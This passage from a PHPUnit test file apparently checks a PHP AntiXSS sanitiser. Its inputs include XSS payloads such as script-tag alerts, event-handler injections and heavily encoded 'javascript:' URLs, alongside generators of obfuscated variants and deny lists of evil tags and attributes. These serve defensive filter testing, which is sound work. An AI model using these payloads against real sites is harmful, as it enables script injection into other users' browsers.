                    'a &lt;script &gt;'                => 'a %s',
                ] as $input => $expected
            ) {
                static::assertSame(
                    \str_replace('%s', $replacement, $expected),
                    $antiXss->xss_clean($input),
                    'testing: ' . $replacement . ' | ' . $input
                );
            }
        }
    }

    public function testSetReplacementPreservesNeverAllowedRegexesFromAListAndChangedDefaults()
    {
        $antiXss = new AntiXSS();
        $antiXss->setReplacement('[old]');
        $antiXss->addNeverAllowedRegex(['123']);
        $antiXss->addNeverAllowedRegex(['<!--' => '[comment]']);
        $antiXss->setReplacement('[new]');

        static::assertSame('[new] 0', $antiXss->xss_clean('123 0'));
        static::assertTrue($antiXss->isXssFound());

        static::assertSame('a [comment] b', $antiXss->xss_clean('a <!-- b'));
        static::assertTrue($antiXss->isXssFound());

        // the other default rules use the new replacement
        static::assertSame('[new]', $antiXss->xss_clean('document.location'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testSetReplacementIsUsedForNeverAllowedRegexesFromAList()
    {
        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedRegex(['secret=.+', 'foo\w+', 'bar\w+']);
        $antiXss->addNeverAllowedRegex(['bar\w+' => '[bar]']);
        static::assertSame('a ', $antiXss->xss_clean('a secret=abcdef'));

        foreach (['[new]', '', '[other]'] as $replacement) {
            $antiXss->setReplacement($replacement);

            // the whole match is replaced, not only its first chars
            static::assertSame('a ' . $replacement, $antiXss->xss_clean('a secret=abcdef'));
            static::assertSame('a ' . $replacement . ' b', $antiXss->xss_clean('a foo123 b'));
            static::assertTrue($antiXss->isXssFound());

            // an own replacement is kept
            static::assertSame('a [bar]', $antiXss->xss_clean('a bar1'));
        }

        $antiXss->removeNeverAllowedRegex(['foo\w+']);
        $antiXss->setReplacement('[new]');
        static::assertSame('a foo123 b', $antiXss->xss_clean('a foo123 b'));
        static::assertFalse($antiXss->isXssFound());

        // also if the replacement was the same as the one of the default rule in between
        $antiXss->addNeverAllowedRegex(['<!--']);
        $antiXss->setReplacement('&lt;!--');
        $antiXss->setReplacement('[new]');
        static::assertSame('a [new] b', $antiXss->xss_clean('a <!-- b'));
    }

    public function testSetReplacementPreservesNeverAllowedRegexMutations()
    {
        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedRegex(['foo123' => '[regex]']);
        $antiXss->removeNeverAllowedRegex(['<!--(.*)-->' => '&lt;!--$1--&gt;']);
        $antiXss->setReplacement('[removed]');

        static::assertSame('[removed]', $antiXss->xss_clean('document.location'));
        static::assertTrue($antiXss->isXssFound());

        static::assertSame('[regex] test', $antiXss->xss_clean('foo123 test'));
        static::assertTrue($antiXss->isXssFound());

        static::assertSame('&lt;!--x-->', $antiXss->xss_clean('<!--x-->'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testCustomSecurityRulesWorkAfterReplacementChange()
    {
        $cases = [
            'custom call string' => [
                static function (AntiXSS $antiXss) {
                    $antiXss->addNeverAllowedCallStrings(['fakescheme']);
                },
                '<a href="fakescheme:test">x</a>',
                '<a href="[removed]">x</a>',
            ],
            'custom javascript callback regex' => [
                static function (AntiXSS $antiXss) {
                    $antiXss->addNeverAllowedJsCallbackRegex(['foo\\.']);
                },
                '<a href="foo.bar">x</a>',
                '<a href="[removed]">x</a>',
            ],
            'custom afterwards string' => [
                static function (AntiXSS $antiXss) {
                    $antiXss->addNeverAllowedStrAfterwards(['foobar']);
                },
                'foobar',
                '[removed]',
            ],
            'custom event attribute' => [
                static function (AntiXSS $antiXss) {
                    $antiXss->addNeverAllowedOnEventsAfterwards(['foobar']);
                },
                '<x foobar="alert(1)">',
                '<x [removed]>',
            ],
            'custom naughty javascript pattern' => [
                static function (AntiXSS $antiXss) {
                    $antiXss->addNaughtyJavascriptPatterns(['customcall']);
                },
                'customcall(1)',
                'customcall&#40;1&#41;',
            ],
            'custom evil attribute' => [
                static function (AntiXSS $antiXss) {
                    $antiXss->addEvilAttributes(['foo\d+']);
                },
                '<x foo123="bar" ok="1">',
                '<x [removed] ok="1">',
            ],
            'custom evil html tag' => [
                static function (AntiXSS $antiXss) {
                    $antiXss->addEvilHtmlTags(['customtag']);
                },
                '<customtag>ok</customtag>',
                '&lt;customtag&gt;ok&lt;/customtag&gt;',
            ],
        ];

        foreach ($cases as $name => $case) {
            $antiXss = new AntiXSS();
            $case[0]($antiXss);
            $antiXss->setReplacement('[removed]');

            static::assertSame($case[2], $antiXss->xss_clean($case[1]), $name);
            static::assertTrue($antiXss->isXssFound(), $name);
        }
    }

    public function testCustomEvilHtmlTagCanBeAddedAndRemoved()
    {
        $antiXss = new AntiXSS();
        $payload = '<customtag>ok</customtag>';

        $antiXss->addEvilHtmlTags(['customtag']);
        static::assertSame('&lt;customtag&gt;ok&lt;/customtag&gt;', $antiXss->xss_clean($payload));
        static::assertTrue($antiXss->isXssFound());

        $antiXss->removeEvilHtmlTags(['customtag']);
        static::assertSame($payload, $antiXss->xss_clean($payload));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testCustomNaughtyJavascriptPatternCanBeAdded()
    {
        $antiXss = (new AntiXSS())->setReplacement('[removed]');

        $payload = 'customcall(1)';
        $antiXss->addNaughtyJavascriptPatterns(['customcall']);

        static::assertSame('customcall&#40;1&#41;', $antiXss->xss_clean($payload));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testRemoveAddRegex()
    {
        // init
        $antiXss = new AntiXSS();

        $testArray = [
            '<!-- <x 1=">" onxxx=1 onAbort="alert(\'foo\');" (text outside tag) -->' => '&lt;!-- <x 1=">"   (text outside tag) -->',
        ];

        $antiXss->removeNeverAllowedRegex(['<!--(.*)-->' => '&lt;!--$1--&gt;']); // allow

        foreach ($testArray as $before => $after) {
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
        }

        $antiXss->addNeverAllowedRegex(['<!--(.*)-->' => '&lt;!--$1--&gt;']); // re-disallow

        // ---

        $testArray = [
            '<!-- <x 1=">" onxxx=1 onAbort="alert(\'foo\');" (text outside tag) -->' => '&lt;!-- &lt;x 1=">"   (text outside tag) --&gt;',
        ];
        foreach ($testArray as $before => $after) {
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
        }
    }

    /**
     * Without a "-->", the comment regex scanned from every "<!--" to the end of the string (quadratic).
     *
     * INFO: the PCRE JIT hides the runtime and a pattern is compiled only once per process, so this needs a fresh
     *       process
     *
     * @runInSeparateProcess
     *
     * @preserveGlobalState disabled
     *
     * @return void
     */
    #[\PHPUnit\Framework\Attributes\RunInSeparateProcess]
    #[\PHPUnit\Framework\Attributes\PreserveGlobalState(false)]
    public function testUnclosedHtmlCommentsWithoutPcreJit()
    {
        $originalJit = \ini_get('pcre.jit');
        \ini_set('pcre.jit', '0');

        // INFO: the output is the same as before
        $testArray = [
            '<!-- a --><!-- b'                   => '&lt;!-- a --&gt;&lt;!-- b',
            '<!-- a --> x <!-- b --> <!-- c > d' => '&lt;!-- a --&gt; x &lt;!-- b --&gt; &lt;!-- c > d',
            '<!-- a <!-- b --> c --> <!--'       => '&lt;!-- a &lt;!-- b --&gt; c --> &lt;!--',
            "<!-- a\n--><!--\n"                  => "&lt;!-- a\n--&gt;&lt;!--\n",
            '<!--><!--->'                        => '&lt;!-->&lt;!---&gt;',
        ];

        try {
            $outputs = [];
            foreach ($testArray as $before => $after) {
                $outputs[$before] = (new AntiXSS())->xss_clean($before);
            }

            // 100 KB (took ~52 seconds before, 49 KB ~13 seconds)
            $antiXss = new AntiXSS();
            $start = \microtime(true);
            $output = $antiXss->xss_clean(\str_repeat('<!--', 25000) . ' >');
            $duration = \microtime(true) - $start;
        } finally {
            \ini_set('pcre.jit', (string) $originalJit);
        }

        static::assertSame($testArray, $outputs);
        static::assertSame(\str_repeat('&lt;!--', 25000) . ' >', $output);
        static::assertTrue($antiXss->isXssFound());
        static::assertLessThan(5.0, $duration);
    }

    public function testXssCleanStringWith3bytes()
    {
        // init
        $antiXss = new AntiXSS();

        $harmStrings = [
            "Hello, i try to <script>alert('Hack');</script> your site"                                     => 'Hello, i try to [removed] your site',
            'Simple clean string'                                                                           => 'Simple clean string',
            "Hello, i try to <script>alert('Hack')</script> your site"                                      => 'Hello, i try to [removed] your site',
            '<a href="http://test.com?param1="+onMouseOver%3D"alert%281%29%3B&step=2&param12=A">test</a>'   => '<a href="http://test.com?param1=">test</a>',
            '<a href="http://test.com?param1="+on💩MouseOver💩%3D"alert%281%29%3B&step=2&param12=A">test</a>' => '<a href="http://test.com?param1=">test</a>',
            '<a href="http://test.com?param1=lall&colon=foo;">test</a>'                                     => '<a href="http://test.com?param1=lall&colon=foo;">test</a>',
            '<a href="http://test.com?param1=lall&colon;=foo;">test</a>'                                    => '<a href="http://test.com?param1=lall&colon;=foo;">test</a>',
            '<a href="http://test.com?param1=lall&colon+lall;">test</a>'                                    => '<a href="http://test.com?param1=lall&colon+lall;">test</a>',
            '<a href="javascript:alert(\'xss\')">xss</a>'                                                   => '<a href="[removed]">xss</a>',
            '<li style="list-style-image: url(alert&#40;0&#41;)">'                                          => '<li [removed]>',
        ];

        $antiXss->setReplacement('[removed]');
        $antiXss->setStripe4byteChars(true);

        foreach ($harmStrings as $before => $after) {
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
        }

        // reset
        $antiXss->setReplacement('')->setStripe4byteChars(false);
    }

    public function testStripe4byteCharsAlsoWithoutXss()
    {
        $testArray = [
            // input => [with this option, without it]
            'plain text'                         => ['plain text', 'plain text'],
            ''                                   => ['', ''],
            "spam \u{1F4A9} eggs"                => ['spam  eggs', "spam \u{1F4A9} eggs"],
            "\u{1F600}"                          => ['', "\u{1F600}"],
            "\u{1F600}\u{1F4A9}a\u{1F600}"       => ['a', "\u{1F600}\u{1F4A9}a\u{1F600}"],
            "<b title=\"\u{1F600}x\">spam</b>"   => ['<b title="x">spam</b>', "<b title=\"\u{1F600}x\">spam</b>"],
            // the first and the last 4-byte char, and one of every possible first byte
            "a\u{10000}b\u{10FFFF}c"             => ['abc', "a\u{10000}b\u{10FFFF}c"],
            "a\u{40000}b\u{80000}c\u{C0000}d"    => ['abcd', "a\u{40000}b\u{80000}c\u{C0000}d"],
            // chars with up to 3 bytes are kept
            "\u{7F}\u{E4}\u{7FF}\u{800}\u{FFEE}" => ["\u{7F}\u{E4}\u{7FF}\u{800}\u{FFEE}", "\u{7F}\u{E4}\u{7FF}\u{800}\u{FFEE}"],
            // a character reference is ASCII only
            'spam &#128512;'                     => ['spam &#128512;', 'spam &#128512;'],
            // not valid UTF-8: the removal does not form a new 4-byte char
            "a\xF0\x9F\u{1F600}\x98\x80b"        => ['ab', "a\xF0\x9F\u{1F600}\x98\x80b"],
            "a\xF0\xF0\x9F\x98\x80\x9F\x98\x80b" => ['ab', "a\xF0\xF0\x9F\x98\x80\x9F\x98\x80b"],
            // ISO-8859-1: "España"
            "Espa\xF1a"                          => ["Espa\xF1a", "Espa\xF1a"],
            "Espa\xF1"                           => ["Espa\xF1", "Espa\xF1"],
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();

            static::assertSame($after[1], $antiXss->xss_clean((string) $before), 'default, testing: ' . $before);
            static::assertFalse($antiXss->isXssFound(), 'default, testing: ' . $before);

            $antiXss->setStripe4byteChars(true);
            static::assertSame($after[0], $antiXss->xss_clean((string) $before), 'testing: ' . $before);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $before);
        }

        // an array of strings
        $antiXss = (new AntiXSS())->setStripe4byteChars(true);
        static::assertSame(
            ['a' => 'spam ', 'b' => ['eggs', 'x']],
            $antiXss->xss_clean(['a' => "spam \u{1F4A9}", 'b' => ['eggs', "\u{1F600}x"]])
        );
        static::assertFalse($antiXss->isXssFound());

        // the type of the input is not changed
        static::assertSame(123, $antiXss->xss_clean(123));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testStripe4byteCharsBeforeTheChecks()
    {
        // the removal forms an attribute that the filter removes
        $antiXss = (new AntiXSS())->setStripe4byteChars(true);
        static::assertSame('<b >spam</b>', $antiXss->xss_clean("<b on\u{1F600}foo=\"bar\">spam</b>"));
        static::assertTrue($antiXss->isXssFound());

        // the character reference in an attribute value that is decoded for the checks
        static::assertSame(
            '<b title="&#128512;" >spam</b>',
            $antiXss->xss_clean('<b title="&#128512;" onfoo="bar">spam</b>')
        );
        static::assertTrue($antiXss->isXssFound());

        // the string needs more passes than "MAX_MAIN_LOOP_PASSES": character references are decoded in the last step
        $nested = \str_repeat('window', 50) . 'window.location' . \str_repeat('.location', 50);
        foreach ([[true, 'bx/bspam  '], [false, "bx/bspam \u{1F600} "]] as list($stripe4byteChars, $expected)) {
            $antiXss = (new AntiXSS())->setStripe4byteChars($stripe4byteChars);
            $output = $antiXss->xss_clean('<b>x</b>spam &#128512; ' . $nested);
            static::assertSame($expected, \substr($output, 0, \strlen($expected)));
            static::assertTrue($antiXss->isXssFound());
        }
    }

    public function testUrlWithCodeIsNotKeptAsText()
    {
        foreach ([
            // a variable
            'javascript: foo',
            ' JavaScript:  foo ',
            "javascript:\nfoo",
            'jav&#97;script&colon; foo',
            // operators that call a function
            'javascript: new Foo',
            'javascript: void new Foo',
            'javascript: x in new Foo',
            // the browser removes newlines and tabs from a URL
            "javascript: fo\no",
            "javascript: ne\nw Foo",
            "javascript: x i\tn new Foo",
            // two statements
            'javascript: Foo%0Abar',
            "javascript: Foo\u{2028}bar",
            // the browser decodes it only once
            'javascript: Foo%25201%2520%0Abar',
            // the result is the last variable
            'javascript: Foo, bar',
            'javascript: Foo + bar',
        ] as $url) {
            $antiXss = new AntiXSS();
            static::assertSame('', \trim($antiXss->xss_clean($url)), 'testing: ' . $url);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $url);
        }

        // the browser ignores control chars and spaces in front of a URL
        foreach (['&#1;', '&#x1f;&Tab;&#32;', "&#009 \n"] as $prefix) {
            $antiXss = new AntiXSS();
            static::assertFalse(\stripos($antiXss->xss_clean($prefix . 'javascript: foo'), 'script'), 'testing: ' . $prefix);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $prefix);
        }
    }

    /**
     * Like the browser: decode the attribute value, then remove the chars that are ignored in a URL.
     */
    private static function isJavaScriptUrl(string $string, string $scheme = 'javascript'): bool
    {
        $url = \ltrim(\html_entity_decode($string, \ENT_QUOTES | \ENT_HTML5, 'UTF-8'), \implode('', \array_map('chr', \range(0, 32))));

        return \stripos(\str_replace(["\t", "\n", "\r"], '', $url), $scheme . ':') === 0;
    }

    /**
     * The browser runs all these strings, if they are used as a link, also if the text looks like a title.
     *
     * @return string[]
     */
    private static function javaScriptUrls(): array
    {
        $urls = [];
        foreach (['javascript:', ' JavaScript:', "\x01java\nscript\t:", '&#1;&#x20;java&#115;cript&Tab;&colon;', 'javascript&#58', '&#x6A;avascript&#x3a;'] as $scheme) {
            foreach ([
                "foo: break foo ; document.body.setAttribute ('x', '1')",
                "foo: do continue foo ; while (0) ; document.body.setAttribute ('x', '1')",
                "class A extends Object /*=*/ { static { document.body.setAttribute('x', '1') } }",
                "0 ? 0 in!/*=*/window : document.body.setAttribute('x', '1')",
                "0 in%0bwindow ? 'dom' : 'x'",
                "0 in\u{FEFF}window ? 'dom' : 'x'",
                "0 in%0bwindow < document.body.setAttribute('x', '1')",
                "0 ? 1+ACAAIAAg-aa : document.body.setAttribute ('x', '1')",
                "0 + &quot Good Parts &quot ; document.body.setAttribute ('x', '1')",
                'Object+0',
                // the value of a variable is shown as html
                'Username',
                'Username, Username',
                'Tips + Tricks',
                'The Good Parts',
                'JavaScript: Username',
                '',
            ] as $text) {
                foreach (['', ' ', '%20', "\u{A0}", 'javascript: '] as $space) {
                    $url = $scheme . $space . $text;
                    if (self::isJavaScriptUrl($url)) { // not e.g. "javascript&#580"
                        $urls[] = $url;
                    }
                }
            }
        }

        return $urls;
    }

    public function testReturnedStringIsNeverAJavaScriptUrl()
    {
        foreach (self::javaScriptUrls() as $url) {
            $antiXss = new AntiXSS();
            $result = $antiXss->xss_clean($url);
            static::assertFalse(self::isJavaScriptUrl($result), 'testing: ' . $url . ' => ' . $result);

            // the application can use the original input, if nothing was found
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $url);

            // the result does not change anymore
            static::assertSame($result, $antiXss->xss_clean($result), 'testing: ' . $url);
        }

        // the text is kept
        $antiXss = new AntiXSS();
        static::assertSame('javascript - 0 in%0bwindow', $antiXss->xss_clean('javascript: 0 in%0bwindow'));
        static::assertSame('javascript - Username', $antiXss->xss_clean('javascript: Username'));

        // an object with "__toString()"
        $object = new class() {
            public function __toString(): string
            {
                return 'javascript: Username';
            }
        };
        /* @phpstan-ignore-next-line | wrong type for the test */
        static::assertSame('javascript - Username', $antiXss->xss_clean($object));
        static::assertTrue($antiXss->isXssFound());

        // linear runtime
        foreach (['&#1;', "\x01", '&#0000', '&Tab;', 'javascript: ', 'javascript&Tab;', 'j&#10;a', 'Foo, ', 'Foo (', ' '] as $part) {
            $start = \microtime(true);
            (new AntiXSS())->xss_clean(\str_repeat($part, 5000) . 'javascript: ' . \str_repeat($part, 5000));
            static::assertLessThan(5.0, \microtime(true) - $start, 'testing: ' . $part);
        }
    }

    /**
     * Decode the whole string again and again, with the functions of PHP in every order.
     */
    private static function isJavaScriptUrlAfterDecoding(string $string, string $scheme = 'javascript'): bool
    {
        $strings = [$string];
        for ($i = 0; $i < 4; ++$i) {
            $decoded = [];
            foreach ($strings as $string) {
                if (self::isJavaScriptUrl($string, $scheme)) {
                    return true;
                }
                $decoded[] = \html_entity_decode($string, \ENT_QUOTES | \ENT_HTML5, 'UTF-8');
                $decoded[] = \htmlspecialchars_decode($string, \ENT_QUOTES);
                $decoded[] = \rawurldecode($string);
                $decoded[] = \urldecode($string);
            }
            $strings = \array_diff(\array_unique($decoded), $strings);
        }

        return false;
    }

    /**
     * Reference for the check of an encoded "javascript:": decode only one encoded char per step, and try every char as the
     * next one. This finds everything that a function can return, also if it decodes only some of the chars or if several
     * functions are used. After that, all control chars and spaces are removed ("+" is a space after "urldecode()").
     *
     * INFO: this has no list of encoded chars, so a char that is missing in the library is found
     */
    private static function isJavaScriptUrlAfterSteps(string $string): bool
    {
        $functions = [
            static function (string $string): string {
                return \html_entity_decode($string, \ENT_QUOTES | \ENT_HTML5, 'UTF-8');
            },
            // the browser decodes a number also without the ";" and for control chars
            static function (string $string): string {
                return (string) \preg_replace_callback('/&#(x[[:xdigit:]]++|\d++);?+/i', static function (array $match): string {
                    $number = \intval(\ltrim($match[1], 'xX'), \stripos($match[1], 'x') === 0 ? 16 : 10);

                    return $number < 128 ? \chr($number) : '~';
                }, $string);
            },
            // the browser does not need the ";" of "&amp;"
            static function (string $string): string {
                return \str_ireplace('&amp', '&', $string);
            },
            static function (string $string): string {
                return \rawurldecode($string);
            },
            // "unescape()" of the browser
            static function (string $string): string {
                return (string) \preg_replace_callback('/%u([[:xdigit:]]{4})/i', static function (array $match): string {
                    return (string) (\json_decode('"\u' . $match[1] . '"') ?? $match[0]);
                }, $string);
            },
            // "innerHTML" of the browser removes NUL bytes
            static function (string $string): string {
                return \str_replace("\x00", '', $string);
            },
        ];

        $spaces = \array_merge(['+'], \array_map('chr', \range(0, 32)));
        $done = [$string => true];
        $todo = [$string];
        while ($todo !== []) {
            $string = (string) \array_pop($todo);
            if (\stripos(\str_replace($spaces, '', $string), 'javascript:') === 0) {
                return true;
            }

            // every function only gets the text up to the next encoded char, so it can not decode more than one
            for ($i = \strcspn($string, "%&\x00"), $length = \strlen($string); $i < $length; $i = $end) {
                $end = $i + 1 + \strcspn($string, "%&\x00", $i + 1);
                foreach ($functions as $function) {
                    $decoded = \substr($string, 0, $i) . $function(\substr($string, $i, $end - $i)) . \substr($string, $end);
                    if (!isset($done[$decoded])) {
                        $done[$decoded] = true;
                        $todo[] = $decoded;
                    }
                }
            }
        }

        return false;
    }

    /**
     * Random strings that are often a "javascript:" URL after decoding, but in most cases not with every function.
     *
     * @return string[]
     */
    private static function randomEncodedJavaScriptUrls(int $count): array
    {
        \mt_srand(426);
        $names = ['&' => '&amp;', '#' => '&num;', '%' => '&percnt;', ';' => '&semi;', ':' => '&colon;', "\t" => '&Tab;', '+' => '&plus;'];
        $strings = [];
        while (\count($strings) < $count) {
            $string = ['', ' ', '+', '%0&fjlig;avascript:', '&#x&fjlig;avascript:'][\mt_rand(0, 4)];
            $string .= (\strlen($string) > 1 ? '' : ['javascript:', 'javascript:', "javascript \n:", 'java script+:'][\mt_rand(0, 3)]) . ['', '1', ';', 'a', '58', ' Foo'][\mt_rand(0, 5)];

            // encode single chars, most of the time a part of an encoded char
            for ($layer = \mt_rand(1, 6); $layer > 0; --$layer) {
                $offset = \mt_rand(0, \strlen($string) - 1);
                if (\mt_rand(0, 2) > 0 && \preg_match_all('/[&%#;:0-9]/', $string, $matches, \PREG_OFFSET_CAPTURE) > 0) {
                    $offset = $matches[0][\mt_rand(0, \count($matches[0]) - 1)][1];
                }
                $char = $string[$offset];
                $encoded = ['%' . \bin2hex($char), '&#' . \ord($char) . ';', '&#0' . \ord($char), '&#x' . \bin2hex($char) . ';', '&#x' . \bin2hex($char), '%u00' . \bin2hex($char), $names[$char] ?? '&#' . \ord($char)][\mt_rand(0, 6)];
                $string = \substr($string, 0, $offset) . $encoded . \substr($string, $offset + 1);
            }

            // and break some of them
            if (\mt_rand(0, 1) === 0) {
                $string = \substr_replace($string, ['', ';', '1', '%', '&', '#', '&#', "\x00", '%00', '&#0;'][\mt_rand(0, 9)], \mt_rand(0, \strlen($string) - 1), \mt_rand(0, 1));
            }
            $strings[] = $string;
        }

        return $strings;
    }

    /**
     * Call the private method directly: "xss_clean()" has other filters, too, so they could hide a bug in it.
     */
    private static function isEncodedJavaScriptUrl(string $string): bool
    {
        return \Closure::bind(static function () use ($string): bool {
            return (new AntiXSS())->_isEncodedNeverAllowedUrl($string);
        }, null, AntiXSS::class)();
    }

    public function testCheckOfEncodedJavaScriptUrlFindsEverythingThatTheReferenceFinds()
    {
        $found = 0;
        $harmless = 0;
        $falseAlarms = 0;
        foreach (self::randomEncodedJavaScriptUrls(3000) as $string) {
            $isReported = self::isEncodedJavaScriptUrl($string);
            if (self::isJavaScriptUrlAfterSteps($string)) {
                ++$found;
                // security: not even one string can be missed
                static::assertTrue($isReported, 'missed: ' . $string);
            } else {
                ++$harmless;
                $falseAlarms += (int) $isReported;
            }
        }
        static::assertGreaterThan(1000, $found);
        static::assertGreaterThan(500, $harmless);

        // no security problem: a harmless string can be reported, but this should not happen often (currently never)
        static::assertLessThanOrEqual($harmless / 100, $falseAlarms);
    }

    public function testReferenceForEncodedJavaScriptUrlHasNoSpecialChars()
    {
        // chars of the private use area are no "%" or "&", also if they are decoded
        foreach (["javascript\u{E000}3A", "javascript\u{E001}colon;", "java\u{E002}script:", 'javascript&#xE000;3A', 'javascript&#57345;colon;', 'javascript%EE%80%803A', 'javascript%uE0003A'] as $string) {
            static::assertFalse(self::isJavaScriptUrlAfterSteps($string), 'testing: ' . $string);
            static::assertFalse(self::isEncodedJavaScriptUrl($string), 'testing: ' . $string);

            // and they do not hide the text behind them
            static::assertTrue(self::isJavaScriptUrlAfterSteps('javascript%3A' . $string), 'testing: ' . $string);
            static::assertTrue(self::isEncodedJavaScriptUrl('javascript%3A' . $string), 'testing: ' . $string);
        }
    }

    /**
     * The library must work without optional PHP extensions (e.g. "ext-ctype"), because "composer.json" does not require
     * them: before, e.g. "ctype_digit()" was used for "&#65;", which is a fatal error without that extension.
     *
     * @return void
     */
    public function testNoFunctionsOfOptionalExtensionsAreUsed()
    {
        $file = (string) (new \ReflectionClass(AntiXSS::class))->getFileName();
        static::assertGreaterThan(100, \preg_match_all('/(?<![\w\\\\])\\\\([a-z_0-9]++)\(/i', (string) \file_get_contents($file), $matches));

        $extensions = [];
        foreach (\array_unique($matches[1]) as $function) {
            if (\function_exists($function)) {
                $extensions[(string) (new \ReflectionFunction($function))->getExtensionName()][] = $function;
            }
        }

        // INFO: "hash" is always there since PHP 7.4, and "filter" is only used for "FILTER_VALIDATE_URL"
        static::assertSame([], \array_diff_key($extensions, \array_flip(['Core', 'standard', 'pcre', 'hash', 'filter'])));

        // numbers with and without "x", as they are read in the check of the returned string
        foreach (['&#65;', '&#x41;', '&#X41', '%41&#65', '&#0;&#x0;'] as $harmless) {
            $antiXss = new AntiXSS();
            static::assertSame($harmless, $antiXss->xss_clean($harmless));
            static::assertFalse($antiXss->isXssFound());
        }
    }

    public function testCheckOfEncodedJavaScriptUrl()
    {
        foreach ([
            'javascript:'                            => true,
            'java%00script%3A'                       => true,
            "java\x00script&#58"                     => true,
            'java&amp;#0;script&colon;'              => true,
            // the first encoded char can be complete, or the next one is a part of it
            'javascript&#58%31;'                     => true,
            'javascript&#5%38;'                      => true,
            '&#1&#48&#54;avascript%3A'               => true,
            ''                                       => false,
            '%'                                      => false,
            '&'                                      => false,
            'javascript'                             => false,
            'javascript%'                            => false,
            'javascript&#580;'                       => false,
            'javascript&#8250;'                      => false,
            'javascript&#99999999999999999999;'      => false,
            'javascript&#x3a3a3a3a3a3a3a3a3a3a3a3a;' => false,
            'javascript&foo; %3A'                    => false,
            'x%3Ajavascript%3A'                      => false,
            // no part of the promise: strings of JavaScript / JSON, and functions that calculate a wrong char
            'javascript\u003a'                       => false,
            'javascript\x3a'                         => false,
            'javascript&#314;'                       => false,
            'javascript&#65594;'                     => false,
            // no part of the promise: the tab or newline is removed before the decoding
            "java%7\t3cript%3A"                      => false,
            "javascript%3\nA"                        => false,
            "javascript&#5\r8;"                      => false,
            // but the browser ignores it behind the decoding
            "java\t%73cript\n%3A"                    => true,
            'java%0973cript%3A'                      => false,
            'java%09%73cript&Tab;%3A'                => true,
            // and code that compresses the html can remove the other spaces and control chars
            'javascript :'                           => true,
            "javascript \n:"                         => true,
            "java\x0B \fscript\x01:"                 => true,
            'javascript%20%0A%3A'                    => true,
            'javascript+%3A'                         => true,
            'java&#32;script&amp;#32;&colon;'        => true,
            'javascript is :'                        => false,
            'javascript %20 3A'                      => false,
            // no part of the promise: other chars are removed
            "javascript\u{A0}:"                      => false,
            'javascript&nbsp;:'                      => false,
            'javascript-:'                           => false,
        ] as $string => $expected) {
            static::assertSame($expected, self::isEncodedJavaScriptUrl((string) $string), 'testing: ' . $string);
        }

        // not clear: the string is too long, or there are too many ways to read it
        static::assertTrue(self::isEncodedJavaScriptUrl(\str_repeat('%20', 100)));
        static::assertTrue(self::isEncodedJavaScriptUrl(\str_repeat('%20', 82) . 'javascript%3A'));
        static::assertTrue(self::isEncodedJavaScriptUrl('javascript' . \str_repeat(' ', 247)));
        static::assertTrue(self::isEncodedJavaScriptUrl(\str_repeat('&#1&#48', 30)));
        static::assertFalse(self::isEncodedJavaScriptUrl(\str_repeat('%20', 60)));
        static::assertFalse(self::isEncodedJavaScriptUrl(\str_repeat('%20', 60) . \str_repeat('x', 1000)));

        // spaces and control chars in front of the text do not count for the limit
        foreach ([' ', "\n", "\t", "\r\n", "\x00", '+', " \n\t"] as $space) {
            foreach ([200, 246, 255, 256, 257, 1000] as $count) {
                $spaces = \str_repeat($space, $count);
                foreach (['', 'Hello', 'JavaScript is nice', '<p>x</p>', '%20x', 'java'] as $harmless) {
                    static::assertFalse(self::isEncodedJavaScriptUrl($spaces . $harmless), 'testing: ' . $count . ' | ' . $harmless);
                }
                foreach (['javascript:', 'javascript%3A x', '%20 javascript&amp;colon; x', 'vbscript : x'] as $url) {
                    static::assertTrue(self::isEncodedJavaScriptUrl($spaces . $url), 'testing: ' . $count . ' | ' . $url);
                }
            }
        }

        // the limit is for all steps together, and not only for the strings that are not checked yet
        //
        // INFO: compared with a string that has only one way to read it, because the time itself depends on the machine
        //       (e.g. with Xdebug): it takes about 2 times longer, and more than 20 times with one limit per string
        $durations = [];
        foreach (['%20', '&#0'] as $part) {
            $crafted = \str_repeat($part, 85);
            $start = \microtime(true);
            for ($i = 0; $i < 200; ++$i) {
                self::isEncodedJavaScriptUrl($crafted);
            }
            $durations[] = \microtime(true) - $start;
        }
        static::assertLessThan(10 * $durations[0], $durations[1]);

        // and this is fast
        foreach (['&#0', '&#9%39', '%25', '&#x&#x', '&#1&#48', '%2%35', "\x00", '&', '%', '&amp', '%%32%35'] as $part) {
            $start = \microtime(true);
            self::isEncodedJavaScriptUrl(\str_repeat($part, 100000));
            static::assertLessThan(0.5, \microtime(true) - $start, 'testing: ' . $part);
        }
    }

    public function testReturnedStringIsNoJavaScriptUrlAfterDecoding()
    {
        foreach ([
            'javascript&amp;colon;',
            'javascript&amp;amp;amp;colon;',
            'JavaScript%3A',
            'javascript%253A',
            'javascript%26colon%3B',
            'java&amp;#115;cript&#x26;#x3a;',
            'java%2573cript%26%2358;',
            '%25256Aavascript%25253A',
            '%u006aavascript%u003a',
            '&amp;Tab;javascript&amp;NewLine;&amp;colon;',
            '%20%01javascript%09%3A',
            // a part of the character reference is encoded
            'javascript&#5%38;',
            'java&%23115;cript&&num;58;',
            '%%36aavascript%3%41',
            // the browser does not need the ";"
            'javascript%26%2358',
            'javascript%26%23X3a',
            'javascript&amp#58;',
            // "htmlspecialchars_decode()" decodes only the "&amp;", and then the ":" ends in front of the "&#49;"
            'javascript&amp;#58&#49;;',
            'javascript&amp;amp;#x3a&#x31;;',
            'java&amp;#115&#99;ript&amp;colon;',
            // "innerHTML" removes NUL bytes
            'java%2500script%253A',
            'java&amp;#0;script&amp;colon;',
            'java&#37;00script%3A',
        ] as $scheme) {
            foreach ([' Foo', ' The Good Parts', ' Tips & Tricks', "\nFoo", ' Foo <b>x</b>', ' <b title="%3A">x</b> &amp;'] as $text) {
                $url = $scheme . $text;

                $antiXss = new AntiXSS();
                static::assertSame('- ' . $url, $antiXss->xss_clean($url), 'testing: ' . $url);
